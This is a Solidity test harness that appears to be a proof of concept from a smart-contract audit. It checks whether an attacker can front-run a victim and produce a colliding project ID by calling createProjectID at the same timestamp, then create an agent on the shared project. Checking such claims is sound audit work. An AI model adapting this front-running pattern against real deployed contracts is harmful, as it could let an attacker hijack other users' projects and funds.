// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Realistic payment setup for createAgentWithToken
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates project at timestamp T
        vm.warp(1000);
        vm.prank(victim);
        bytes32 victimProject = blueprint.createProjectID();

        // Attacker attempts to create a colliding project at the same timestamp
        vm.prank(attacker);
        bytes32 attackerProject = blueprint.createProjectID();

        // Claimed vulnerability: collision allows project takeover
        assertEq(victimProject, attackerProject, "no collision");

        // If collision had succeeded, attacker would create an agent on the shared project
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            attackerProject,
            "attackerProposal",
            address(0),
            "serverURL",
            address(mockToken)
        );
    }
}
